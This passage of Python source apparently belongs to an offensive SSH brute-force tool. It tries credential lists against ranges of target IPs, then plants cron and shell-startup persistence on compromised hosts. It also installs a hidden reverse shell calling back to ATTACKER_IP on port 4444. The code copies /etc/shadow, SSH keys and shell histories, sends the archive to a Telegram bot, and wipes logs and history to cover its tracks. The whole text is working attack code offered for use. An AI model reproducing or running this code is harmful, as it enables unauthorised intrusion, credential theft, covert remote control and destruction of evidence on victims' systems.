            f'echo "@reboot /tmp/backdoor.sh" >> /var/spool/cron/crontabs/{username}'
        ]
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            for cmd in cron_commands:
                try:
                    client.exec_command(cmd, timeout=5)
                except:
                    continue
            
            client.close()
        except:
            pass

    def modify_rc_files(self, target, username, password):
        rc_files = [
            '.bashrc',
            '.profile',
            '.bash_profile',
            '.zshrc'
        ]
        
        backdoor_command = 'nohup /tmp/.hidden_backdoor >/dev/null 2>&1 &'
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            for rc_file in rc_files:
                try:
                    client.exec_command(f'echo "{backdoor_command}" >> /home/{username}/{rc_file}', timeout=5)
                except:
                    continue
            
            client.close()
        except:
            pass

    def install_backdoor(self, target, username, password):
        backdoor_script = '''#!/bin/bash
while true; do
    bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1 2>/dev/null
    sleep 30
done
        '''
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            sftp = client.open_sftp()
            with sftp.file('/tmp/.hidden_backdoor', 'w') as f:
                f.write(backdoor_script)
            
            sftp.chmod('/tmp/.hidden_backdoor', 0o755)
            sftp.close()
            
            client.exec_command('nohup /tmp/.hidden_backdoor >/dev/null 2>&1 &', timeout=5)
            client.close()
        except:
            pass

    def exfiltrate_data(self, target, username, password):
        exfil_files = [
            '/etc/passwd',
            '/etc/shadow',
            '/etc/hosts',
            '/etc/ssh/ssh_config',
            '/home/*/.bash_history',
            '/home/*/.ssh/*',
            '/var/log/*.log'
        ]
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            sftp = client.open_sftp()
            exfil_dir = os.path.join(self.data_dir, f'exfil_{target}_{datetime.now().strftime("%Y%m%d_%H%M%S")}')
            os.makedirs(exfil_dir, exist_ok=True)
            
            for pattern in exfil_files:
                try:
                    files = sftp.listdir(os.path.dirname(pattern))
                    for file in files:
                        if fnmatch.fnmatch(file, os.path.basename(pattern)):
                            try:
                                remote_path = os.path.join(os.path.dirname(pattern), file)
                                local_path = os.path.join(exfil_dir, file)
                                sftp.get(remote_path, local_path)
                            except:
                                continue
                except:
                    continue
            
            sftp.close()
            client.close()
            
            if os.listdir(exfil_dir):
                self.compress_and_send(exfil_dir)
        except:
            pass

    def compress_and_send(self, directory):
        try:
            import tarfile
            archive_name = f'{directory}.tar.gz'
            
            with tarfile.open(archive_name, 'w:gz') as tar:
                tar.add(directory, arcname=os.path.basename(directory))
            
            if self.telegram_bot and self.telegram_chat_id:
                try:
                    with open(archive_name, 'rb') as f:
                        self.telegram_bot.send_document(self.telegram_chat_id, f)
                except:
                    pass
        except:
            pass

    def cleanup_traces(self, target, username, password):
        cleanup_commands = [
            'history -c',
            'rm -f ~/.bash_history',
            'rm -f ~/.ssh/known_hosts',
            'find /var/log -type f -exec sh -c \'echo "" > {}\' \\;',
            'journalctl --vacuum-time=1s'
        ]
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            for cmd in cleanup_commands:
                try:
                    client.exec_command(cmd, timeout=5)
                except:
                    continue
            
            client.close()
        except:
            pass

    def run(self):
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}SSH BRUTE FORCE MASTER - ADVANCED EDITION{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        
        if not self.running:
            print(f"{Fore.RED}[!] Tool not initialized properly{Style.RESET_ALL}")
            return
        
        print(f"{Fore.YELLOW}[*] Initializing attack...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Threads: {self.max_threads}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Timeout: {self.timeout}s{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Retries: {self.retries}{Style.RESET_ALL}")
        
        self.load_targets()
        self.load_credentials()
        
        if self.targets.empty():
            print(f"{Fore.RED}[!] No targets loaded{Style.RESET_ALL}")
            return
        
        if self.credentials.empty():
            print(f"{Fore.RED}[!] No credentials loaded{Style.RESET_ALL}")
            return
        
        print(f"{Fore.GREEN}[+] Targets loaded: {self.targets.qsize()}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[+] Credentials loaded: {self.credentials.qsize()}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[+] Starting brute force attack...{Style.RESET_ALL}")
        
        threads = []
        for i in range(min(self.max_threads, self.targets.qsize())):
            thread = threading.Thread(target=self.brute_worker, daemon=True)
            thread.start()
            threads.append(thread)
            self.active_threads += 1
        
        try:
            while any(thread.is_alive() for thread in threads) and self.running:
                time.sleep(1)
                
                if self.verbosity >= 1:
                    elapsed = datetime.now() - self.start_time
                    print(f"\r{Fore.CYAN}[*] Elapsed: {elapsed} | Attempted: {self.total_tried} | Found: {self.total_found} | Active: {self.active_threads}{Style.RESET_ALL}", end='')
        except KeyboardInterrupt:
            self.running = False
        
        self.targets.join()
        self.credentials.join()
        
        for thread in threads:
            thread.join(timeout=5)
        
        print(f"\n{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}ATTACK COMPLETED{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[+] Total attempted: {self.total_tried}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[+] Total found: {self.total_found}{Style.RESET_ALL}")
        
        if self.found_credentials:
            print(f"{Fore.GREEN}[+] Found credentials:{Style.RESET_ALL}")
            for target, username, password in self.found_credentials:
                print(f"{Fore.GREEN}    {target}:{username}:{password}{Style.RESET_ALL}")
        
        if self.save_session:
            print(f"{Fore.YELLOW}[*] Session saved to: {self.session_file}{Style.RESET_ALL}")
        
        if self.database:
            print(f"{Fore.YELLOW}[*] Database updated: {self.database_file}{Style.RESET_ALL}")
        
        if self.telegram_bot:
            print(f"{Fore.YELLOW}[*] Telegram bot active{Style.RESET_ALL}")

    def load_targets(self):
        target_sources = [
            'targets.txt',
            'ip_list.txt',
            'hosts.txt',
            os.path.join(self.data_dir, 'targets.txt')
        ]
        
        for source in target_sources:
            if os.path.exists(source):
                try:
                    with open(source, 'r', encoding=self.encoding) as f:
                        for line in f:
                            line = line.strip()
                            if line and not line.startswith('#'):
                                if '/' in line:
                                    try:
                                        network = ipaddress.ip_network(line, strict=False)
                                        for ip in network.hosts():
                                            self.targets.put(str(ip))
                                    except:
                                        continue
                                else:
                                    self.targets.put(line)
                except:
                    continue
        
        if self.targets.empty():
            print(f"{Fore.YELLOW}[*] Enter targets manually (one per line, empty line to finish):{Style.RESET_ALL}")
            while True:
                try:
                    target = input().strip()
                    if not target:
                        break
                    self.targets.put(target)
                except EOFError:
                    break

    def load_credentials(self):
        if self.combo_file and os.path.exists(self.combo_file):
            try:
                with open(self.combo_file, 'r', encoding=self.encoding) as f:
                    for line in f:
                        line = line.strip()
                        if line and ':' in line:
                            parts = line.split(':', 1)
                            if len(parts) == 2:
                                self.credentials.put((parts[0].strip(), parts[1].strip()))
            except:
                pass
        
        for wordlist in self.wordlist_files:
            if os.path.exists(wordlist):
                try:
                    with open(wordlist, 'r', encoding=self.encoding, errors='ignore') as f:
                        for line in f:
                            line = line.strip()
                            if line:
                                if ':' in line:
                                    parts = line.split(':', 1)
                                    self.credentials.put((parts[0], parts[1] if len(parts) > 1 else ''))
                                else:
                                    self.credentials.put((line, ''))
                except:
                    continue
        
        if self.credentials.empty():
            print(f"{Fore.YELLOW}[*] Enter username:password pairs (one per line, empty to finish):{Style.RESET_ALL}")
            while True:
                try:
                    cred = input().strip()
                    if not cred:
                        break
                    if ':' in cred:
                        user, pwd = cred.split(':', 1)
                        self.credentials.put((user.strip(), pwd.strip()))
                except EOFError:
                    break

def main():
    tool = SSHBruteForceMaster()
    tool.run()

if __name__ == '__main__':
    main()